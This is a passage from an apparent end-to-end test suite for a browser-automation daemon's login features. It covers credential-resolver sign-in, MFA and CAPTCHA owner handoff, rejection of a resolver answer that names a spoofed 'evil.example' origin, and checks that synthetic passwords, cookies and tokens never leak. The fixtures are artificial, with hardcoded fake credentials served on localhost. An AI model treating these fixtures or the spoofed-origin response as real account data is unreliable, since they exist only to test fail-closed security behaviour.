            "--digest",
            session.digest,
            "--origin",
            reauthAppOrigin,
            "--allowed-auth-origin",
            reauthIdpOrigin.replace("127.0.0.1", "localhost"),
            "--login-url",
            `${reauthAppOrigin}/start-reauth`,
            "--authenticated-prefix",
            "/reauth-complete",
            "--purpose",
            "Protected hop refusal check",
            ...stack.targetArgs(chrome),
          );
          expect(isObject(protectedHopRefused.error) && protectedHopRefused.error.code).toBe(
            "protected_domain",
          );
        } finally {
          await closeAndVerify(session);
        }
      }

      // 5. Localized RU/KK MFA/CAPTCHA & RU rejection gates -> clean handoff without bypass!
      {
        const session = await stack.open(chrome, "reauth-ru-kk-gates");
        try {
          const ruMfaStarted = performance.now();
          const ruMfa = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            reauthAppOrigin,
            "--allowed-auth-origin",
            reauthIdpOrigin,
            "--login-url",
            `${reauthIdpOrigin}/ru-mfa`,
            "--authenticated-prefix",
            "/reauth-complete",
            "--purpose",
            "Localized RU MFA and CAPTCHA gate",
            ...stack.targetArgs(chrome),
          );
          recordReauth("localized_ru_mfa_captcha_handoff", ruMfaStarted);
          recordedReports.push(ruMfa);
          expect(ruMfa).toMatchObject({
            outcome: "owner_handoff_required",
            handoff_reason: "user_presence_or_mfa_required",
            autofill_used: false,
          });

          const kkMfaStarted = performance.now();
          const kkMfa = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            reauthAppOrigin,
            "--allowed-auth-origin",
            reauthIdpOrigin,
            "--login-url",
            `${reauthIdpOrigin}/kk-mfa`,
            "--authenticated-prefix",
            "/reauth-complete",
            "--purpose",
            "Localized KK MFA gate",
            ...stack.targetArgs(chrome),
          );
          recordReauth("localized_kk_mfa_handoff", kkMfaStarted);
          recordedReports.push(kkMfa);
          expect(kkMfa).toMatchObject({
            outcome: "owner_handoff_required",
            handoff_reason: "user_presence_or_mfa_required",
            autofill_used: false,
          });

          const rejStarted = performance.now();
          const ruRejected = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            reauthAppOrigin,
            "--allowed-auth-origin",
            reauthIdpOrigin,
            "--login-url",
            `${reauthIdpOrigin}/ru-rejected`,
            "--authenticated-prefix",
            "/reauth-complete",
            "--purpose",
            "Localized RU rejection gate",
            ...stack.targetArgs(chrome),
          );
          recordReauth("localized_ru_rejection_handoff", rejStarted);
          recordedReports.push(ruRejected);
          expect(ruRejected).toMatchObject({
            outcome: "owner_handoff_required",
            handoff_reason: "login_rejected",
            autofill_used: false,
          });
        } finally {
          await closeAndVerify(session);
        }
      }

      // 6. Verify zero plaintext fake passwords or query secrets in any report or local journal.
      const combinedEvidence = JSON.stringify(recordedReports) + stack.journal();
      for (const secret of [
        "SynthReauthSolo!5001",
        "SynthMultiPass!5201",
        "SynthMultiPass!5202",
        "SynthIdpAlice!5301",
        "SynthIdpBob!5302",
        "NeverLeakSoloReauthQuery",
        "NeverLeakReauthQuery",
      ]) {
        expect(combinedEvidence).not.toContain(secret);
      }

      expect((await chrome.tabs()).some((tab) => tab.id === ownerTab)).toBe(true);
      console.info(`[oxi-e2e-reauth-latency] samples=${JSON.stringify(reauthLatencies)}`);
    } finally {
      await chrome.selectTelemetry("off").catch(() => undefined);
      await Promise.all([
        reauthSoloServer.stop(true),
        reauthMultiServer.stop(true),
        reauthEmptyServer.stop(true),
        reauthIdpServer.stop(true),
        reauthAppServer.stop(true),
      ]);
    }
  }, 180_000);

  test("executes host-side [credential_resolver] 1-page, 2-step, same-URL SPA async login/OTP, fail-closed outcomes, and zero secret leaks on Chrome Beta", async () => {
    const onePagePosts: { username: string; password: string }[] = [];
    const twoStepUsers: string[] = [];
    const twoStepPasswords: string[] = [];
    const spaPosts: { username: string; password: string; delayed: boolean }[] = [];
    let mfaHits = 0;
    let ambigHits = 0;
    let deniedHits = 0;
    let spaAuthedMode = false;

    const appServer = Bun.serve({
      port: 0,
      hostname: "127.0.0.1",
      async fetch(req) {
        const url = new URL(req.url);
        const cookies = req.headers.get("cookie") ?? "";
        if (url.pathname === "/login" && req.method === "GET") {
          return new Response(
            `<!doctype html><title>Resolver Login</title>
             <form method="POST" action="/login">
               <label>Email <input type="email" name="email" autocomplete="username"></label>
               <label>Password <input type="password" name="password" autocomplete="current-password"></label>
               <button type="submit">Sign in</button>
             </form>`,
            { headers: { "content-type": "text/html; charset=utf-8" } },
          );
        }
        if (url.pathname === "/login" && req.method === "POST") {
          const form = new URLSearchParams(await req.text());
          const username = form.get("email") ?? "";
          const password = form.get("password") ?? "";
          onePagePosts.push({ username, password });
          if (username === "resolver-ops@synth.example" && password === "SynthResOnePage!9801") {
            return new Response(null, {
              status: 302,
              headers: {
                location: "/dashboard?secret=NeverExposeResQuery",
                "set-cookie": "res_session=SynthResCookie9801; Path=/; HttpOnly",
              },
            });
          }
          return new Response(
            `<!doctype html><title>Rejected</title><p role="alert">Invalid credentials</p>`,
            { status: 401, headers: { "content-type": "text/html; charset=utf-8" } },
          );
        }
        if (url.pathname === "/idp-callback") {
          return new Response(null, {
            status: 302,
            headers: {
              location: "/dashboard?secret=NeverExposeIdpQuery",
              "set-cookie": "res_session=SynthResCookie9802; Path=/; HttpOnly",
            },
          });
        }
        if (url.pathname === "/dashboard") {
          if (
            cookies.includes("res_session=SynthResCookie9801") ||
            cookies.includes("res_session=SynthResCookie9802")
          ) {
            return new Response(
              `<!doctype html><title>Resolver Dashboard</title><main><h1>Resolver Dashboard</h1><p>Signed in cleanly.</p></main>`,
              { headers: { "content-type": "text/html; charset=utf-8" } },
            );
          }
          return new Response(null, { status: 302, headers: { location: "/login" } });
        }
        if (url.pathname === "/mfa") {
          if (req.method === "POST") {
            mfaHits += 1;
          }
          return new Response(
            `<!doctype html><title>MFA Gate</title>
             <h1>Two-Factor Verification Code</h1>
             <form method="POST" action="/mfa">
               <input type="password" name="password">
               <input type="text" name="otp" autocomplete="one-time-code" placeholder="6-digit code">
               <button type="submit">Verify</button>
             </form>`,
            { headers: { "content-type": "text/html; charset=utf-8" } },
          );
        }
        if (url.pathname === "/ambig-login") {
          ambigHits += 1;
          return new Response(`<!doctype html><form><input type="password"></form>`, {
            headers: { "content-type": "text/html; charset=utf-8" },
          });
        }
        if (url.pathname === "/denied-login") {
          deniedHits += 1;
          return new Response(`<!doctype html><form><input type="password"></form>`, {
            headers: { "content-type": "text/html; charset=utf-8" },
          });
        }
        return new Response("not found", { status: 404 });
      },
    });
    const appOrigin = `http://127.0.0.1:${appServer.port}`;

    const idpServer = Bun.serve({
      port: 0,
      hostname: "127.0.0.1",
      async fetch(req) {
        const url = new URL(req.url);
        if (url.pathname === "/step1" && req.method === "GET") {
          return new Response(
            `<!doctype html><title>Step 1</title>
             <form method="POST" action="/step1">
               <label>Account <input type="email" name="email" autocomplete="username"></label>
               <button type="submit">Next</button>
             </form>`,
            { headers: { "content-type": "text/html; charset=utf-8" } },
          );
        }
        if (url.pathname === "/step1" && req.method === "POST") {
          const form = new URLSearchParams(await req.text());
          const email = form.get("email") ?? "";
          twoStepUsers.push(email);
          return new Response(null, {
            status: 302,
            headers: { location: `/step2?acct=${encodeURIComponent(email)}` },
          });
        }
        if (url.pathname === "/step2" && req.method === "GET") {
          const acct = url.searchParams.get("acct") ?? "twostep-ops@synth.example";
          return new Response(
            `<!doctype html><title>Step 2</title>
             <div data-identifier="${acct}">${acct}</div>
             <form method="POST" action="/step2">
               <input type="password" name="password" autocomplete="current-password">
               <button type="submit">Sign in</button>
             </form>`,
            { headers: { "content-type": "text/html; charset=utf-8" } },
          );
        }
        if (url.pathname === "/step2" && req.method === "POST") {
          const form = new URLSearchParams(await req.text());
          const password = form.get("password") ?? "";
          twoStepPasswords.push(password);
          if (password === "SynthResTwoStep!9802") {
            return new Response(null, {
              status: 302,
              headers: { location: `${appOrigin}/idp-callback` },
            });
          }
          return new Response(`<!doctype html><p role="alert">Incorrect password</p>`, {
            status: 401,
            headers: { "content-type": "text/html; charset=utf-8" },
          });
        }
        return new Response("not found", { status: 404 });
      },
    });
    const idpOrigin = `http://127.0.0.1:${idpServer.port}`;

    const notFoundServer = Bun.serve({
      port: 0,
      hostname: "127.0.0.1",
      fetch() {
        return new Response(
          `<!doctype html><title>No Saved Cred</title>
           <form method="POST" action="/login">
             <input type="email" name="email">
             <input type="password" name="password">
             <button type="submit">Sign in</button>
           </form>`,
          { headers: { "content-type": "text/html; charset=utf-8" } },
        );
      },
    });
    const notFoundOrigin = `http://127.0.0.1:${notFoundServer.port}`;

    // Synthetic same-URL SPA ('/' serves loading shell -> async auth check -> login form or dashboard,
    // and async 202 login submission mounts autocomplete="one-time-code" at the exact same URL '/').
    const spaServer = Bun.serve({
      port: 0,
      hostname: "127.0.0.1",
      async fetch(req) {
        const url = new URL(req.url);
        if (url.pathname === "/") {
          return new Response(
            `<!doctype html>
             <title>Synthetic SPA</title>
             <div id="root"><p>Loading workspace...</p></div>
             <script>
               const root = document.getElementById("root");
               function renderDashboard() {
                 root.textContent = "";
                 const main = document.createElement("main");
                 const h1 = document.createElement("h1");
                 h1.textContent = "SPA Dashboard";
                 const p = document.createElement("p");
                 p.textContent = "Workspace active";
                 main.append(h1, p);
                 root.append(main);
               }
               function renderOtp() {
                 root.textContent = "";
                 const form = document.createElement("form");
                 const h2 = document.createElement("h2");
                 h2.textContent = "Enter verification code";
                 const input = document.createElement("input");
                 input.type = "text";
                 input.name = "otp";
                 input.setAttribute("autocomplete", "one-time-code");
                 const btn = document.createElement("button");
                 btn.type = "submit";
                 btn.textContent = "Verify";
                 form.append(h2, input, btn);
                 root.append(form);
               }
               function renderLogin() {
                 root.textContent = "";
                 const form = document.createElement("form");
                 const email = document.createElement("input");
                 email.type = "email";
                 email.name = "email";
                 email.setAttribute("autocomplete", "username");
                 const pw = document.createElement("input");
                 pw.type = "password";
                 pw.name = "password";
                 pw.setAttribute("autocomplete", "current-password");
                 const btn = document.createElement("button");
                 btn.type = "submit";
                 btn.textContent = "Sign in";
                 form.addEventListener("submit", async (ev) => {
                   ev.preventDefault();
                   const payload = JSON.stringify({ username: email.value, password: pw.value });
                   if (location.search === "?delayed") {
                     email.readOnly = true;
                     pw.readOnly = true;
                     btn.disabled = true;
                   } else {
                     root.textContent = "Submitting...";
                   }
                   const res = await fetch("/api/auth/login" + location.search, {
                     method: "POST",
                     headers: { "content-type": "application/json" },
                     body: payload,
                   });
                   if (res.status === 202) {
                     renderOtp();
                   } else if (res.ok) {
                     renderDashboard();
                   }
                 });
                 form.append(email, pw, btn);
                 root.append(form);
               }
               (async () => {
                 const res = await fetch("/api/auth/me");
                 if (res.ok) {
                   renderDashboard();
                 } else {
                   renderLogin();
                 }
               })();
             </script>`,
            { headers: { "content-type": "text/html; charset=utf-8" } },
          );
        }
        if (url.pathname === "/api/auth/me") {
          await Bun.sleep(250);
          return spaAuthedMode
            ? Response.json({ authenticated: true }, { status: 200 })
            : Response.json({ authenticated: false }, { status: 401 });
        }
        if (url.pathname === "/api/auth/login" && req.method === "POST") {
          const body = (await req.json()) as { username?: string; password?: string };
          const delayed = url.search === "?delayed";
          spaPosts.push({
            username: String(body.username ?? ""),
            password: String(body.password ?? ""),
            delayed,
          });
          await Bun.sleep(delayed ? 2_000 : 250);
          return Response.json({ mfa_required: true }, { status: 202 });
        }
        return new Response("not found", { status: 404 });
      },
    });
    const spaOrigin = `http://127.0.0.1:${spaServer.port}`;

    // Synthetic external resolver script executed directly by the daemon under env_clear().
    const resolverImpl = stack.writeResolverScript(
      "resolver.ts",
      `const raw = await new Response(Bun.stdin.stream()).text();
const req = JSON.parse(raw.trim());
const loginUrl = String(req.login_url ?? "");
const allowedOrigin = String(req.allowed_origin ?? "");
const hops = Array.isArray(req.allowed_auth_origins) ? req.allowed_auth_origins : [];
let out;
if (loginUrl.includes("/ambig-login")) {
  out = { status: "ambiguous" };
} else if (loginUrl.includes("/denied-login")) {
  out = { status: "denied" };
} else if (loginUrl.includes("wrong_origin=1")) {
  out = { status: "ok", matched_origin: "https://evil.example", username: "bad@synth.example", password: "SynthResWrongOrigin!9804", credential_id: "acct:wrong" };
} else if (allowedOrigin === ${JSON.stringify(notFoundOrigin)}) {
  out = { status: "not_found" };
} else if (loginUrl.startsWith(${JSON.stringify(idpOrigin)}) && hops.includes(${JSON.stringify(idpOrigin)})) {
  out = { status: "ok", matched_origin: ${JSON.stringify(idpOrigin)}, username: "twostep-ops@synth.example", password: "SynthResTwoStep!9802", credential_id: "acct:e2e-twostep" };
} else if (allowedOrigin === ${JSON.stringify(spaOrigin)}) {
  out = { status: "ok", matched_origin: ${JSON.stringify(spaOrigin)}, username: "spa-ops@synth.example", password: "SynthResSpa!9803", credential_id: "acct:e2e-spa" };
} else if (loginUrl.includes("/mfa")) {
  out = { status: "ok", matched_origin: ${JSON.stringify(appOrigin)}, username: "mfa-ops@synth.example", password: "SynthResMfa!9805", credential_id: "acct:e2e-mfa" };
} else if (allowedOrigin === ${JSON.stringify(appOrigin)}) {
  out = { status: "ok", matched_origin: ${JSON.stringify(appOrigin)}, username: "resolver-ops@synth.example", password: "SynthResOnePage!9801", credential_id: "acct:e2e-onepage" };
} else {
  out = { status: "not_found" };
}
process.stdout.write(JSON.stringify(out) + "\\n");
`,
    );
    const resolverWrapper = stack.writeResolverScript(
      "resolver.sh",
      `#!/bin/sh\nexec ${JSON.stringify(process.execPath)} ${JSON.stringify(resolverImpl)}\n`,
    );

    const resolverLatencies: { scenario: string; ms: number }[] = [];
    const recordResolverLatency = (scenario: string, startedMs: number): void => {
      resolverLatencies.push({
        scenario,
        ms: Math.round((performance.now() - startedMs) * 10) / 10,
      });
    };
    const recordedReports: JsonObject[] = [];
    const spyFramesDump: string[] = [];

    const closeResolverSession = async (session: OpenedSession): Promise<void> => {
      const owned = await stack.ownedTabs(session);
      await stack.closeSession(chrome, session).catch(() => undefined);
      if (owned.length > 0) {
        await expectGone(owned);
      }
    };

    try {
      stack.writeConfig(300_000, { command: resolverWrapper, timeoutMs: 5_000 });
      await stack.stopDaemon("SIGTERM");
      await stack.startDaemon();
      await stack.waitReady(chrome);
      await chrome.selectTelemetry("full");

      // 1 & 2. 1-page resolver login + post-login dashboard verification + already_authenticated check
      {
        const session = await stack.open(chrome, "res-1page");
        const spy = await connectRawCdpSpy(session.socketPath, session.token);
        try {
          await spy.send("Target.setAutoAttach", {
            autoAttach: true,
            waitForDebuggerOnStart: false,
            flatten: true,
          });
          await waitFor("resolver 1page initial attach", () =>
            spy.events.find((ev) => ev.method === "Target.attachedToTarget"),
          );

          const started = performance.now();
          const report = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            appOrigin,
            "--login-url",
            `${appOrigin}/login`,
            "--authenticated-prefix",
            "/dashboard",
            "--purpose",
            "1-page host credential resolver login",
            ...stack.targetArgs(chrome),
          );
          recordResolverLatency("1page_resolver_login", started);
          recordedReports.push(report);
          expect(report).toMatchObject({
            type: "session_login",
            session_id: session.sessionId,
            outcome: "authenticated",
            handoff_reason: null,
            final_origin: appOrigin,
            final_path: "/dashboard",
            autofill_used: false,
            credential_source: "resolver",
            credential_id: "acct:e2e-onepage",
          });
          expect(onePagePosts).toContainEqual({
            username: "resolver-ops@synth.example",
            password: "SynthResOnePage!9801",
          });
          spyFramesDump.push(JSON.stringify(spy.frames));
          await spy.close();

          // Verify authenticated dashboard is accessible via stock Playwright executor with 0 password inputs!
          const exec = await stack.connect(session);
          try {
            const pages = exec.context.pages();
            const dashPage = pages.find((p) => p.url().startsWith(`${appOrigin}/dashboard`));
            expect(dashPage).toBeDefined();
            expect(await dashPage?.locator("h1").innerText()).toBe("Resolver Dashboard");
            expect(await dashPage?.locator('input[type="password"]').count()).toBe(0);
          } finally {
            await exec.close();
          }

          // Already authenticated on settled tab -> already_authenticated, credential_source: "none", 0 extra POSTs!
          const postsBefore = onePagePosts.length;
          const alreadyStarted = performance.now();
          const already = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--tab-id",
            String(report.tab_id),
            "--origin",
            appOrigin,
            "--login-url",
            `${appOrigin}/login`,
            "--authenticated-prefix",
            "/dashboard",
            "--purpose",
            "Verify already_authenticated skips resolver fill",
            ...stack.targetArgs(chrome),
          );
          recordResolverLatency("already_authenticated_skip", alreadyStarted);
          recordedReports.push(already);
          expect(already).toMatchObject({
            outcome: "already_authenticated",
            autofill_used: false,
            credential_source: "none",
            final_origin: appOrigin,
            final_path: "/dashboard",
          });
          expect(already.credential_id).toBeUndefined();
          expect(onePagePosts.length).toBe(postsBefore);
        } finally {
          await spy.close().catch(() => undefined);
          await closeResolverSession(session);
        }
      }

      // 3. 2-step cross-origin login (username -> Next -> password -> Submit across allowed_auth_origins)
      {
        const session = await stack.open(chrome, "res-2step");
        try {
          const started = performance.now();
          const report = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            appOrigin,
            "--allowed-auth-origin",
            idpOrigin,
            "--login-url",
            `${idpOrigin}/step1`,
            "--authenticated-prefix",
            "/dashboard",
            "--account-hint",
            "twostep-ops@synth.example",
            "--purpose",
            "2-step cross-origin resolver login",
            ...stack.targetArgs(chrome),
          );
          recordResolverLatency("2step_cross_origin_resolver_login", started);
          recordedReports.push(report);
          expect(report).toMatchObject({
            outcome: "authenticated",
            autofill_used: false,
            credential_source: "resolver",
            credential_id: "acct:e2e-twostep",
            final_origin: appOrigin,
            final_path: "/dashboard",
          });
          expect(twoStepUsers).toContain("twostep-ops@synth.example");
          expect(twoStepPasswords).toContain("SynthResTwoStep!9802");
        } finally {
          await closeResolverSession(session);
        }
      }

      // 4. Resolver not_found -> falls back to passive Chrome autofill -> no_saved_credential
      {
        const session = await stack.open(chrome, "res-not-found");
        try {
          const started = performance.now();
          const report = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            notFoundOrigin,
            "--login-url",
            `${notFoundOrigin}/login`,
            "--authenticated-prefix",
            "/dashboard",
            "--purpose",
            "Resolver not_found fallback check",
            ...stack.targetArgs(chrome),
          );
          recordResolverLatency("resolver_not_found_fallback", started);
          recordedReports.push(report);
          expect(report).toMatchObject({
            outcome: "owner_handoff_required",
            handoff_reason: "no_saved_credential",
            autofill_used: false,
            credential_source: "none",
          });
        } finally {
          await closeResolverSession(session);
        }
      }

      // 5 & 6. Resolver ambiguous, denied, and wrong matched_origin fail closed in daemon with 0 form hits
      {
        const session = await stack.open(chrome, "res-fail-closed");
        try {
          const ambig = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            appOrigin,
            "--login-url",
            `${appOrigin}/ambig-login`,
            "--authenticated-prefix",
            "/dashboard",
            "--purpose",
            "Resolver ambiguous check",
            ...stack.targetArgs(chrome),
          );
          recordedReports.push(ambig);
          expect(ambig).toMatchObject({
            outcome: "owner_handoff_required",
            handoff_reason: "account_picker_required",
            credential_source: "none",
            autofill_used: false,
          });
          expect(ambigHits).toBe(0);

          const denied = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            appOrigin,
            "--login-url",
            `${appOrigin}/denied-login`,
            "--authenticated-prefix",
            "/dashboard",
            "--purpose",
            "Resolver denied check",
            ...stack.targetArgs(chrome),
          );
          recordedReports.push(denied);
          expect(denied).toMatchObject({
            outcome: "owner_handoff_required",
            handoff_reason: "no_saved_credential",
            credential_source: "none",
            autofill_used: false,
          });
          expect(deniedHits).toBe(0);

          const wrongOrigin = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            appOrigin,
            "--login-url",
            `${appOrigin}/login?wrong_origin=1`,
            "--authenticated-prefix",
            "/dashboard",
            "--purpose",
            "Resolver wrong matched_origin check",
            ...stack.targetArgs(chrome),
          );
          recordedReports.push(wrongOrigin);
          expect(wrongOrigin).toMatchObject({
            outcome: "owner_handoff_required",
            handoff_reason: "no_saved_credential",
            credential_source: "none",
            autofill_used: false,
          });
        } finally {
          await closeResolverSession(session);
        }
      }

      // 7. MFA/CAPTCHA gate with valid resolver credential -> fails closed, 0 submits, blind barrier armed!
      {
        const session = await stack.open(chrome, "res-mfa");
        const spy = await connectRawCdpSpy(session.socketPath, session.token);
        try {
          const started = performance.now();
          const mfa = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            appOrigin,
            "--login-url",
            `${appOrigin}/mfa`,
            "--authenticated-prefix",
            "/dashboard",
            "--purpose",
            "Resolver MFA fail-closed gate",
            ...stack.targetArgs(chrome),
          );
          recordResolverLatency("mfa_gate_fail_closed", started);
          recordedReports.push(mfa);
          expect(mfa).toMatchObject({
            outcome: "owner_handoff_required",
            handoff_reason: "user_presence_or_mfa_required",
            credential_source: "none",
            autofill_used: false,
          });
          expect(mfaHits).toBe(0);

          // Blind barrier MUST remain armed after MFA owner handoff!
          const blocked = await spy.send("Target.createTarget", { url: `${appOrigin}/dashboard` });
          expect(isObject(blocked.error)).toBe(true);
          expect(isObject(blocked.error) ? blocked.error.data : undefined).toBe(
            "unauthorized_caller",
          );
          spyFramesDump.push(JSON.stringify(spy.frames));
        } finally {
          await spy.close().catch(() => undefined);
          await closeResolverSession(session);
        }
      }

      // 8a. Synthetic same-URL SPA ('/' matches both login_url and authenticated_url_prefix):
      //     250ms loading shell -> async 401 mounts email+password -> resolver fills & submits ->
      //     250ms spinner or 2s read-only form -> async 202 mounts autocomplete="one-time-code" -> MFA handoff
      //     with blind barrier armed (NEVER premature already_authenticated, NEVER false authenticated)!
      for (const delayed of [false, true]) {
        spaAuthedMode = false;
        const postsBefore = spaPosts.length;
        const session = await stack.open(chrome, delayed ? "res-spa-delayed" : "res-spa-otp");
        let spy: RawCdpSpy | undefined;
        try {
          spy = await connectRawCdpSpy(session.socketPath, session.token);
          const started = performance.now();
          const spaOtp = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            spaOrigin,
            "--login-url",
            delayed ? `${spaOrigin}/?delayed` : `${spaOrigin}/`,
            "--authenticated-prefix",
            "/",
            "--purpose",
            "Same-URL SPA async login and OTP gate",
            ...stack.targetArgs(chrome),
          );
          recordResolverLatency(
            delayed ? "same_url_spa_delayed_otp" : "same_url_spa_step1_to_otp",
            started,
          );
          recordedReports.push(spaOtp);
          expect(spaOtp).toMatchObject({
            outcome: "owner_handoff_required",
            handoff_reason: "user_presence_or_mfa_required",
            credential_source: "none",
            autofill_used: false,
          });
          const posts = spaPosts.slice(postsBefore);
          expect(posts).toHaveLength(1);
          expect(posts).toContainEqual({
            username: "spa-ops@synth.example",
            password: "SynthResSpa!9803",
            delayed,
          });

          // Blind barrier MUST remain armed on the OTP screen!
          const blocked = await spy.send("Target.createTarget", { url: `${spaOrigin}/` });
          expect(isObject(blocked.error)).toBe(true);
          expect(isObject(blocked.error) ? blocked.error.data : undefined).toBe(
            "unauthorized_caller",
          );
          spyFramesDump.push(JSON.stringify(spy.frames));
        } finally {
          await spy?.close().catch(() => undefined);
          await closeResolverSession(session);
        }
      }

      // 8b. Same synthetic SPA when already authenticated (250ms loading shell -> async 200 dashboard):
      //     cleanly settles and returns already_authenticated (credential_source: "none") without touching creds!
      {
        spaAuthedMode = true;
        const postsBefore = spaPosts.length;
        const session = await stack.open(chrome, "res-spa-authed");
        try {
          const started = performance.now();
          const spaAuthed = await stack.cli(
            "session",
            "login",
            session.sessionId,
            "--digest",
            session.digest,
            "--origin",
            spaOrigin,
            "--login-url",
            `${spaOrigin}/`,
            "--authenticated-prefix",
            "/",
            "--purpose",
            "Same-URL SPA already authenticated check",
            ...stack.targetArgs(chrome),
          );
          recordResolverLatency("same_url_spa_already_authenticated", started);
          recordedReports.push(spaAuthed);
          expect(spaAuthed).toMatchObject({
            outcome: "already_authenticated",
            credential_source: "none",
            autofill_used: false,
            final_origin: spaOrigin,
            final_path: "/",
          });
          expect(spaAuthed.credential_id).toBeUndefined();
          expect(spaPosts.length).toBe(postsBefore);
        } finally {
          await closeResolverSession(session);
        }
      }

      // 9. Zero secret leakage proof across reports, diagnostics, chrome.storage.session/local, and CDP spy!
      const storageSession = JSON.stringify(
        await chrome.inExtension("chrome.storage.session.get(null)"),
      );
      const storageLocal = JSON.stringify(
        await chrome.inExtension("chrome.storage.local.get(null)"),
      );
      const metadataEvidence =
        JSON.stringify(recordedReports) + stack.journal() + storageSession + storageLocal;
      for (const secret of [
        "SynthResOnePage!9801",
        "SynthResTwoStep!9802",
        "SynthResSpa!9803",
        "SynthResWrongOrigin!9804",
        "SynthResMfa!9805",
        "SynthResCookie9801",
        "SynthResCookie9802",
        "NeverExposeResQuery",
        "NeverExposeIdpQuery",
      ]) {
        expect(metadataEvidence).not.toContain(secret);
      }
      const spyEvidence = spyFramesDump.join("");
      for (const secret of [
        "SynthResOnePage!9801",
        "SynthResTwoStep!9802",
        "SynthResSpa!9803",
        "SynthResWrongOrigin!9804",
        "SynthResMfa!9805",
        "SynthResCookie9801",
        "SynthResCookie9802",
        "/login",
      ]) {
        expect(spyEvidence).not.toContain(secret);
      }
      console.info(`[oxi-e2e-resolver-latency] samples=${JSON.stringify(resolverLatencies)}`);
    } finally {
      await chrome.selectTelemetry("off").catch(() => undefined);
      stack.writeConfig(300_000);
      await stack.stopDaemon("SIGTERM").catch(() => undefined);
      await stack.startDaemon().catch(() => undefined);
      await stack.waitReady(chrome).catch(() => undefined);
      await Promise.all([
        appServer.stop(true),
        idpServer.stop(true),
        notFoundServer.stop(true),
        spaServer.stop(true),
      ]);
    }
  }, 180_000);

  test("real daemon-backed SessionBridge hands off and releases live tabs without closing them or leaking recovery_digest", async () => {
    const daemonSocket = join(stack.root, "run/daemon.sock");
    const artifacts = join(stack.root, "artifacts");
    const preservedTabIds: number[] = [];

    try {
      // 1. Packaged CLI subprocess wired with --control-socket / --session-id / --recovery-digest
      //    invokes handoff() -> daemon CloseSession { keep_tabs: true } and preserves the live tab
      //    even when the CLI exits without --keep-session.
      const handoffSession = await stack.open(chrome, "bridge-handoff");
      const handoffTabs = await stack.ownedTabs(handoffSession);
      expect(handoffTabs.length).toBeGreaterThan(0);
      preservedTabIds.push(...handoffTabs);

      const child = Bun.spawn(
        [
          process.execPath,
          join(import.meta.dir, "index.ts"),
          "--cdp-socket",
          handoffSession.socketPath,
          "--session-token",
          handoffSession.token,
          "--control-socket",
          daemonSocket,
          "--session-id",
          handoffSession.sessionId,
          "--recovery-digest",
          handoffSession.digest,
          "--agent-id",
          "e2e-agent",
          "--task-id",
          "e2e-handoff",
          "--artifacts-dir",
          artifacts,
        ],
        {
          env: buildMinimalExecutorEnv(artifacts),
          stdin: "pipe",
          stdout: "pipe",
          stderr: "pipe",
        },
      );

      child.stdin.write(
        `${JSON.stringify({
          id: "handoff-live",
          code: `
            await page.goto(${JSON.stringify(`${fixtures.url}/app`)});
            return await handoff({
              reason: "Owner verification requested",
              instructions: "Review the open order tab",
              showCard: false,
            });
          `,
        })}\n`,
      );
      child.stdin.write(`${JSON.stringify({ shutdown: true })}\n`);
      child.stdin.end();

      const [stdout, stderr, exitCode] = await Promise.all([
        new Response(child.stdout).text(),
        new Response(child.stderr).text(),
        child.exited,
      ]);
      expect(exitCode).toBe(0);
      const responseLine = stdout
        .split("\n")
        .map((line) => line.trim())
        .filter((line) => line.length > 0)
        .map((line) => JSON.parse(line) as JsonObject)
        .find((msg) => msg.id === "handoff-live");
      expect(responseLine?.ok).toBe(true);
      expect(String(responseLine?.output ?? "")).toContain('"status": "requested"');
      expect(String(responseLine?.output ?? "")).toContain("Owner verification requested");

      // Never leak recovery_digest or session token in stdout, stderr, or local diagnostic journal.
      const combinedLogs = `${stdout}\n${stderr}\n${stack.journal()}`;
      expect(combinedLogs).not.toContain(handoffSession.digest);
      expect(combinedLogs).not.toContain(handoffSession.token);

      // Session transitioned cleanly out of the daemon while preserving exact tab IDs ungrouped.
      expect((await stack.cli("session", "list")).sessions).toEqual([]);
      expect(await chrome.groups()).toEqual([]);
      const tabsAfterHandoff = await chrome.tabs();
      for (const id of handoffTabs) {
        const live = tabsAfterHandoff.find((tab) => tab.id === id);
        expect(live).toBeDefined();
        expect(live?.groupId).toBe(NO_GROUP);
        expect(live?.url).toBe(`${fixtures.url}/app`);
      }

      // 2. Direct ExecutorSession wired with createDaemonSessionBridge executes releasePage()
      //    with keepTabOpen: true against the live daemon and preserves the exact tab ID.
      const releaseSession = await stack.open(chrome, "bridge-release");
      const releaseTabs = await stack.ownedTabs(releaseSession);
      expect(releaseTabs.length).toBeGreaterThan(0);
      preservedTabIds.push(...releaseTabs);

      const executor = await connectSessionOverUnixSocket({
        socketPath: releaseSession.socketPath,
        sessionToken: releaseSession.token,
        artifactsDir: artifacts,
        bridge: createDaemonSessionBridge({
          controlSocketPath: daemonSocket,
          sessionId: releaseSession.sessionId,
          recoveryDigest: releaseSession.digest,
        }),
      });
      try {
        const agentPage = await executor.ensurePage();
        await agentPage.goto(`${fixtures.url}/app`);
        const releaseResult = await releasePage(executor, {
          reason: "Hand over for owner review",
          keepTabOpen: true,
        });
        expect(releaseResult).toEqual({
          released: true,
          keepTabOpen: true,
          reason: "Hand over for owner review",
        });
      } finally {
        await executor.close().catch(() => undefined);
      }

      expect((await stack.cli("session", "list")).sessions).toEqual([]);
      expect(await chrome.groups()).toEqual([]);
      const tabsAfterRelease = await chrome.tabs();
      for (const id of releaseTabs) {
        const live = tabsAfterRelease.find((tab) => tab.id === id);
        expect(live).toBeDefined();
        expect(live?.groupId).toBe(NO_GROUP);
        expect(live?.url).toBe(`${fixtures.url}/app`);
      }

